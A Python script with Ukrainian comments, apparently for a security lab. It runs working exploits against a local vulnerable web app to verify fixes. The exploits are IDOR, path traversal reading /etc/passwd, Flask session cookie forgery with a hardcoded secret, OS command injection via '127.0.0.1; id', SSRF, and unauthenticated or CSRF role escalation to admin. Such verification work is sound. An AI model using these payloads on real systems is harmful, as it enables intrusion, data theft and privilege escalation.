"""Скрипт підтвердження експлуатації 6 профільних вразливостей (VULN-01..VULN-06) у lab05_vulnapp.

Запускається проти http://127.0.0.1:8080 у стані 'before' (lab05_vulnapp_before) та 'after' (lab05_vulnapp_after).
Порядок перевірок: спочатку не-мутуючі (read-only), потім мутуючі (VULN-02, VULN-04),
щоб у доказах 'before' ролі користувачів kovalenko та melnyk залишалися 'user'.
"""

from __future__ import annotations

import argparse
import hashlib
import json
from pathlib import Path

from flask.json.tag import TaggedJSONSerializer
from itsdangerous import URLSafeTimedSerializer
import requests

BASE_URL = "http://127.0.0.1:8080"

# ТЕСТОВИЙ КЛЮЧ - не використовувати поза стендом (лише для перевірки VULN-05)
KNOWN_WEAK_SECRET = "bpz-docflow-dev-secret-2026"


def _login(login_name: str, password: str) -> requests.Session:
    s = requests.Session()
    s.post(f"{BASE_URL}/login", json={"login": login_name, "password": password}, timeout=5)
    return s


def _csrf_headers(s: requests.Session) -> dict[str, str]:
    resp = s.get(f"{BASE_URL}/api/csrf-token", timeout=5)
    if resp.status_code == 200:
        tok = resp.json().get("csrf_token", "")
        if tok:
            return {"X-CSRF-Token": tok}
    return {}


def forge_flask_cookie(secret_key: str, payload: dict) -> str:
    serializer = URLSafeTimedSerializer(
        secret_key=secret_key,
        salt="cookie-session",
        serializer=TaggedJSONSerializer(),
        signer_kwargs={"key_derivation": "hmac", "digest_method": hashlib.sha1},
    )
    return serializer.dumps(payload)


def _extract_marker(text: str, marker: str, max_len: int = 400) -> str:
    idx = text.find(marker)
    if idx != -1:
        start = max(0, idx - 60)
        end = min(len(text), idx + len(marker) + 120)
        return text[start:end]
    return text[:max_len]


def run_all_pocs() -> dict:
    results = {}

    # 1. VULN-01 (read-only): ВРАЗЛИВІСТЬ 5 (CWE-639) - IDOR: kovalenko читає чужий документ /document/8 (melnyk)
    s_kov = _login("kovalenko", "koval-2026")
    r1 = s_kov.get(f"{BASE_URL}/document/8", timeout=5)
    r1_api = s_kov.get(f"{BASE_URL}/api/document/8", timeout=5)
    results["VULN-01"] = {
        "marker": "ВРАЗЛИВІСТЬ 5 (CWE-639)",
        "name": "Горизонтальний IDOR у /document/8",
        "request": "GET /document/8 та /api/document/8 (як kovalenko, id=2)",
        "status_code": r1.status_code,
        "api_status_code": r1_api.status_code,
        "response_snippet": _extract_marker(r1_api.text, "CONFIDENTIAL-DOC-8-MELNYK", 500),
        "exploited": r1.status_code == 200 and "CONFIDENTIAL-DOC-8-MELNYK" in r1.text,
    }

    # 2. VULN-03 (read-only): ВРАЗЛИВІСТЬ 9 (CWE-22) - Path Traversal у /download
    r3 = requests.get(f"{BASE_URL}/download", params={"name": "../../etc/passwd"}, timeout=5)
    r3_auth = s_kov.get(f"{BASE_URL}/download", params={"name": "../../etc/passwd"}, timeout=5)
    r3_own = s_kov.get(f"{BASE_URL}/download", params={"name": "kovalenko_report.txt"}, timeout=5)
    results["VULN-03"] = {
        "marker": "ВРАЗЛИВІСТЬ 9 (CWE-22)",
        "name": "Обхід каталогів (Path Traversal) у /download",
        "request": "GET /download?name=../../etc/passwd",
        "status_code": r3.status_code,
        "auth_traversal_status": r3_auth.status_code,
        "own_file_status": r3_own.status_code,
        "response_snippet": _extract_marker(r3.text, "root:x:0:0:", 300),
        "exploited": r3.status_code == 200 and "root:x:0:0:" in r3.text,
    }

    # 3. VULN-05 (read-only): ВРАЗЛИВІСТЬ 1 (CWE-798/565) - підробка сесійної cookie адміністратора
    forged = forge_flask_cookie(KNOWN_WEAK_SECRET, {"uid": 1, "login": "admin", "role": "admin"})
    r5 = requests.get(f"{BASE_URL}/api/me", cookies={"session": forged}, timeout=5)
    results["VULN-05"] = {
        "marker": "ВРАЗЛИВІСТЬ 1 (CWE-798 / CWE-565)",
        "name": "Підробка сесійної cookie через жорстко закодований SECRET_KEY",
        "request": "GET /api/me з підробленою cookie (uid=1, role=admin)",
        "status_code": r5.status_code,
        "response_snippet": r5.text[:250],
        "exploited": r5.status_code == 200 and '"admin"' in r5.text,
    }

    # 4. VULN-06 (read-only): ВРАЗЛИВІСТЬ 13 (CWE-862/78) - неавторизований /admin/ping та ін'єкція команд ОС
    r6 = requests.get(f"{BASE_URL}/admin/ping", params={"host": "127.0.0.1; id"}, timeout=5)
    s_admin = _login("admin", "admin-lab-2026")
    r6_admin_cmdi = s_admin.get(f"{BASE_URL}/admin/ping", params={"host": "127.0.0.1; id"}, timeout=5)
    r6_admin_ok = s_admin.get(f"{BASE_URL}/admin/ping", params={"host": "127.0.0.1"}, timeout=5)
    results["VULN-06"] = {
        "marker": "ВРАЗЛИВІСТЬ 13 (CWE-862 / CWE-78)",
        "name": "Неавторизований /admin/ping та ін'єкція команд ОС (shell=True)",
        "request": "GET /admin/ping?host=127.0.0.1; id (без входу)",
        "status_code": r6.status_code,
        "admin_cmdi_status": r6_admin_cmdi.status_code,
        "admin_ping_ok_status": r6_admin_ok.status_code,
        "response_snippet": _extract_marker(r6.text, "uid=", 600),
        "exploited": r6.status_code == 200 and "uid=" in r6.text,
    }

    # 5. BONUS SSRF (read-only): ВРАЗЛИВІСТЬ 10 (CWE-918)
    r_ssrf = s_kov.get(f"{BASE_URL}/fetch", params={"url": "http://internal:5001/secret"}, timeout=5)
    results["BONUS_SSRF"] = {
        "marker": "ВРАЗЛИВІСТЬ 10 (CWE-918)",
        "name": "SSRF до внутрішньої служби internal:5001/secret",
        "request": "GET /fetch?url=http://internal:5001/secret (як kovalenko)",
        "status_code": r_ssrf.status_code,
        "response_snippet": r_ssrf.text[:250],
        "exploited": r_ssrf.status_code == 200 and "SSRF-FLAG" in r_ssrf.text,
    }

    # 6. VULN-02 (mutating): ВРАЗЛИВІСТЬ 12 (CWE-862) - відсутність перевірки прав на /admin/users та зміні ролі
    r2_list = requests.get(f"{BASE_URL}/admin/users?format=json", timeout=5)
    r2_role = requests.post(f"{BASE_URL}/admin/users/2/role", json={"role": "admin"}, timeout=5)
    results["VULN-02"] = {
        "marker": "ВРАЗЛИВІСТЬ 12 (CWE-862)",
        "name": "Відсутність контролю доступу на /admin/users та зміні ролі",
        "request": "GET /admin/users?format=json + POST /admin/users/2/role (без входу)",
        "status_code": r2_list.status_code,
        "role_status_code": r2_role.status_code,
        "response_snippet": r2_list.text[:500],
        "role_response_snippet": r2_role.text[:200],
        "exploited": r2_list.status_code == 200 and "password_hash" in r2_list.text and r2_role.status_code == 200,
    }

    # 7. VULN-04 (mutating): ВРАЗЛИВІСТЬ 8 (CWE-352) - CSRF та зміна ролі у POST /profile
    s_mel = _login("melnyk", "melnyk-2026")
    r4_before = s_mel.get(f"{BASE_URL}/api/me", timeout=5)
    r4 = s_mel.post(
        f"{BASE_URL}/profile",
        json={"email": "melnyk@docflow.local", "role": "admin"},
        timeout=5,
    )
    r4_csrf_headers = _csrf_headers(s_mel)
    r4_with_csrf = s_mel.post(
        f"{BASE_URL}/profile",
        json={"email": "melnyk@docflow.local", "role": "admin"},
        headers=r4_csrf_headers,
        timeout=5,
    )
    r4_me = s_mel.get(f"{BASE_URL}/api/me", timeout=5)
    results["VULN-04"] = {
        "marker": "ВРАЗЛИВІСТЬ 8 (CWE-352)",
        "name": "CSRF та неконтрольована зміна ролі у POST /profile",
        "request": "POST /profile {\"role\":\"admin\"} без CSRF-токена (як melnyk)",
        "status_code": r4.status_code,
        "csrf_role_status": r4_with_csrf.status_code,
        "me_before": r4_before.text[:200],
        "me_after": r4_me.text[:200],
        "exploited": r4.status_code == 200 and '"role":"admin"' in r4_me.text.replace('"role": "admin"', '"role":"admin"'),
    }

    return results


def main() -> None:
    parser = argparse.ArgumentParser(description="Перевірка 6 профільних вразливостей + SSRF у lab05_vulnapp")
    parser.add_argument("--out", required=True, help="Шлях до вихідного JSON-файлу")
    args = parser.parse_args()

    res = run_all_pocs()
    out_path = Path(args.out)
    out_path.parent.mkdir(parents=True, exist_ok=True)
    out_path.write_text(json.dumps(res, ensure_ascii=False, indent=2), encoding="utf-8")

    for vid, info in res.items():
        state = "EXPLOITED" if info["exploited"] else "BLOCKED"
        print(f"{vid} [{state}] HTTP={info['status_code']} ({info['marker']}) - {info['name']}")


if __name__ == "__main__":
    main()
